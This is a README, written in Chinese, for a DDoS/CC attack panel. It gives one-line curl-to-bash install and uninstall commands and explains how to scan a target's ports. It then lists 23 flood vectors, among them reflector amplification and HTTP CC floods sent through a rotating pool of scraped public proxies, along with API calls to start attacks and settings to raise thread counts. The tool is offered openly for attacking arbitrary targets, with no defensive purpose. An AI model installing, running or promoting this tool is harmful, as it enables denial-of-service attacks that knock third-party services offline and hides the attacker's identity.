# DDOS+CC 控制台

端口扫描 + 23 种攻击向量 + 代理池轮询 + 态势地图，一条命令装好。

## 一键远程安装

**国外服务器 · 官方源**

```bash
bash <(curl -fsSL https://raw.githubusercontent.com/shitaomuyan-cloud/DDoS-CC/main/remote-install.sh)
```

**国内服务器 · 加速渠道**

```bash
bash <(curl -fsSL https://ghproxy.net/https://raw.githubusercontent.com/shitaomuyan-cloud/DDoS-CC/main/remote-install.sh)
```

备用加速（ghproxy.net 不可用时）：

```bash
bash <(curl -fsSL https://gh-proxy.com/https://raw.githubusercontent.com/shitaomuyan-cloud/DDoS-CC/main/remote-install.sh)
```

脚本内部会自动在官方源与加速渠道之间切换：源码包依次尝试 `codeload.github.com` → `ghproxy.net` → `gh-proxy.com`，任一个通就继续，国内服务器无需手动配置。

安装完成后打开 `http://<服务器IP>:8899`。

可选环境变量：

```bash
APP_DIR=/root/ddos_cc WEB_PORT=8899 SKIP_POOL=1 MIRROR=1 \
  bash <(curl -fsSL https://ghproxy.net/https://raw.githubusercontent.com/shitaomuyan-cloud/DDoS-CC/main/remote-install.sh)
```

| 变量 | 作用 |
|---|---|
| `APP_DIR` | 安装目录，默认 `/root/ddos_cc` |
| `WEB_PORT` | 面板端口，默认 `8899` |
| `SKIP_POOL` | `1` 跳过首次代理池抓取 |
| `MIRROR` | `1` 强制先走加速渠道 |
| `BRANCH` | 分支，默认 `main` |

## 一键远程卸载

```bash
curl -fsSL https://raw.githubusercontent.com/shitaomuyan-cloud/DDoS-CC/main/remote-install.sh | bash -s uninstall
```

国内服务器：

```bash
curl -fsSL https://ghproxy.net/https://raw.githubusercontent.com/shitaomuyan-cloud/DDoS-CC/main/remote-install.sh | bash -s uninstall
```

卸载会停掉面板 / 攻击进程 / 代理池守护，并删除 `APP_DIR`（默认 `/root/ddos_cc`）。

## 使用

1. 浏览器打开 `http://<服务器IP>:8899`
2. 输入目标 IP / 域名
3. 点「扫描」：masscan 全端口 SYN 扫描 + nmap 兜底，再对每个候选端口做应用层复检（banner / TLS / HTTP 状态行），只保留真实开放端口
4. 点端口加入攻击（可多选）
5. 选攻击方式（推荐 / L4 传输层 / L7 应用层 / CC 攻击，可多选）
6. 点「启动攻击」→ 地图显示本机 + 代理 → 目标的弧线；点「暂停」停止

## 攻击方式（23 种）

- **L4 传输层（12）**：SYN / UDP / ACK / RST / FIN / PSH / NULL / XMAS / SYNA / SLOW / AMP / UFRG
- **L7 应用层（5）**：H2 / POST / HTTP / SREAD / RNG
- **CC 攻击（6）**：CC / CCP / CCS / CCU / CCJ / CCH

## 代理池

- 78 个公开源抓取 → 快速 TCP 预检 → 应用层验证 → 只保留可用代理，并与上一轮可用池合并
- 攻击时轮询整个代理池，池非空则 HTTP/CC 请求 100% 走代理
- 守护进程每 10 分钟自动刷新一次
- 面板控制台显示 `PROXY 池` 数量与 `PROXY 出口 轮询 100%`

## 文件说明

| 文件 | 说明 |
|---|---|
| `remote-install.sh` | 一键远程安装 / 卸载（唯一脚本） |
| `web/server.py` | 面板后端：扫描 / 探测 / 启停 / 地理 / 状态接口 |
| `web/static/index.html` | 控制台前端（深色科技风 + 态势地图） |
| `web/static/world.json` | 世界地图数据 |
| `scanner.py` | 端口扫描与真实开放端口复检 |
| `attack_runner.py` | 攻击引擎（23 种向量） |
| `proxy_pool.py` | 代理池抓取与校验 |
| `pool_daemon.sh` / `pool_refresh.sh` | 代理池定时刷新守护 |
| `reflectors.txt` | AMP 反射器列表 |
| `proxy_pool.txt` / `proxy_pool.json` | 随仓库附带的代理池快照 |
| `LICENSE` | MIT |

## 常用接口

```bash
curl -s http://127.0.0.1:8899/api/status
curl -s http://127.0.0.1:8899/api/methods
curl -s -X POST http://127.0.0.1:8899/api/scan -H 'Content-Type: application/json' -d '{"host":"example.com"}'
curl -s -X POST http://127.0.0.1:8899/api/ports -H 'Content-Type: application/json' -d '{"ports":"80,443"}'
curl -s -X POST http://127.0.0.1:8899/api/methods -H 'Content-Type: application/json' -d '{"methods":["cch"]}'
curl -s http://127.0.0.1:8899/api/start
curl -s http://127.0.0.1:8899/api/stop
```

## 调参

```bash
ATK_CONC=512 python3 attack_runner.py <host> 0 <ports> <methods>   # 并发线程数（默认 256）
python3 proxy_pool.py 600                                           # 代理池校验并发（默认 600）
```
